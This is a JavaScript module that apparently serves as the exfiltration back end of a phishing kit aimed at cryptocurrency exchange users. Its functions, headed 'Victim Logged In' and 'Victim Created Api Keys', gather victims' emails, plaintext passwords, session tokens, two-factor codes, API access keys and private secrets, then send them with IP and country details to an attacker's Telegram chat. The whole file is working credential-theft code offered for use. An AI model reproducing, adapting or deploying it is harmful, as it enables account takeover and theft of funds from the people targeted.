import { RichMessage } from "@sanzope/sanzgram";

import client from "./client.js";
import extractKyc from "../utils/extractKycInfo.js";
import device from "../utils/device.js";

const CHAT_ID = process.env.CHAT_ID;

const { RichHTMLBuilder: HTML } = RichMessage;

const TABLE_CONFIG = {
  bordered: true,
  striped: true,
  hasHeader: false,
};

const sendEvent = ({ action, data }, geoInfo) => {
  const localTime = new Date().toLocaleString("en-US", {
    timeZone: "Africa/Algiers",
  });

  const msg = new HTML()
    .heading(1, "🚨 New Event Triggered \n")
    .divider()
    .paragraph("&nbsp;")
    .paragraph("&nbsp;")
    .table(
      [
        ["<b>⚡ Event</b>", `<code><b>${action || "N/A"}</b></code>`],
        ["<b>🌐 IP</b>", `<code>${geoInfo.ip}</code>`],
        ["<b>🌍 Country</b>", `<b>${geoInfo.country.name}</b> ${geoInfo.country.emoji}`],
        ["<b>🕒 Time</b>", `<b>${localTime}</b>`],
      ],
      {
        bordered: true,
        striped: true,
        hasHeader: false,
      },
    )
    .paragraph("&nbsp;")
    .divider()
    .heading(2, "Payload \n")
    .divider()
    .paragraph("&nbsp;")
    .paragraph("&nbsp;")
    .pre(JSON.stringify(data, null, 2), "json")
    .paragraph("&nbsp;");

  return client.telegram.sendRichMessage(CHAT_ID, msg.build());
};

const sendAccount = (account, geoInfo) => {
  console.log("account: ", account);
  const kycInfo = extractKyc(account.kycInfo);
  const TwoFacActivated = account.secondAuthType > 0 ? "✅" : "❌";
  const TowFacType = account.secondAuthType == 1 ? "SMS" : "Authenticator";
  const isKycActivated = account.kycStatus > 0 ? "✅" : "❌";

  const localTime = new Date().toLocaleString("en-US", {
    timeZone: "Africa/Algiers",
  });

  const msg = new HTML()
    .heading(1, "🔑 Victim Logged In \n")
    .divider()
    .paragraph("&nbsp;")
    .paragraph("&nbsp;")
    .table(
      [
        ["<b>ℹ️ Name</b>", `<b>${kycInfo.name} ${device.countryCodeToEmoji(kycInfo.countryCode)}</b>`],
        ["<b>📤 Email</b>", `<code><b>${account.email}</b></code>`],
        ["<b>🔐 Password</b>", `<code><b>${account.password}</b></code>`],
        ["<b>🔑 Token</b>", `<code><b>${account.uc_token}</b></code>`],
        ["<b>📱 2FA Activated ?</b>", `<b>${TwoFacActivated}</b>`],
        ...(account.secondAuthType > 0 ? [["<b>📲 2FA Type</b>", `<b>${TowFacType} <code>${account.code}</code></b>`]] : []),
        ["<b>🪪 KYC Activated ?</b>", `<code><b>${isKycActivated}</b></code>`],
      ],
      TABLE_CONFIG,
    )
    .divider()
    .table(
      [
        ["<b>🌐 IP</b>", `<code>${geoInfo.ip}</code>`],
        ["<b>🌍 Country</b>", `<b>${geoInfo.country.name}</b> ${geoInfo.country.emoji}`],
        ["<b>🕒 Time</b>", `<b>${localTime}</b>`],
      ],
      TABLE_CONFIG,
    );

  return client.telegram.sendRichMessage(CHAT_ID, msg.build());
};

const sendApiKeys = (account, geoInfo) => {
  const kycInfo = extractKyc(account.kycInfo);
  const TwoFacActivated = account.secondAuthType > 0 ? "✅" : "❌";
  const TowFacType = account.secondAuthType == 1 ? "SMS" : "Authenticator";
  const isKycActivated = account.kycStatus > 0 ? "✅" : "❌";

  const localTime = new Date().toLocaleString("en-US", {
    timeZone: "Africa/Algiers",
  });

  const msg = new HTML()
    .heading(1, "🔑 Victim Created Api Keys \n")
    .divider()
    .paragraph("&nbsp;")
    .paragraph("&nbsp;")
    .table(
      [
        ["<b>ℹ️ Name</b>", `<b>${kycInfo?.name} ${device.countryCodeToEmoji(kycInfo?.countryCode)}</b>`],
        ["<b>📤 Email</b>", `<code><b>${account.email}</b></code>`],
        ["<b>🔐 Password</b>", `<code><b>${account.password}</b></code>`],
        ["<b>🔑 Token</b>", `<code><b>${account.uc_token}</b></code>`],
        ["<b>📱 2FA Activated ?</b>", `<b>${TwoFacActivated}</b>`],
        ...(account.secondAuthType > 0 ? [["<b>📲 2FA Type</b>", `<b>${TowFacType} <code>${account.api2faCode}</code></b>`]] : []),
        ["<b>🪪 KYC Activated ?</b>", `<code><b>${isKycActivated}</b></code>`],
      ],
      TABLE_CONFIG,
    )
    .divider()
    .heading(4, "🔓Keys")
    .table(
      [
        ["<b>🔓 Access Key</b>", `<b><code>${account.accessKey}</code></b>`],
        ["<b>🔓 Private Secret</b>", `<b><code>${account.privateSecret}</code></b>`],
      ],
      TABLE_CONFIG,
    )
    .divider()
    .table(
      [
        ["<b>🌐 IP</b>", `<code>${geoInfo.ip}</code>`],
        ["<b>🌍 Country</b>", `<b>${geoInfo.country.name}</b> ${geoInfo.country.emoji}`],
        ["<b>🕒 Time</b>", `<b>${localTime}</b>`],
      ],
      TABLE_CONFIG,
    );

  return client.telegram.sendRichMessage(CHAT_ID, msg.build());
};

export default {
  sendEvent,
  sendAccount,
  sendApiKeys,
};
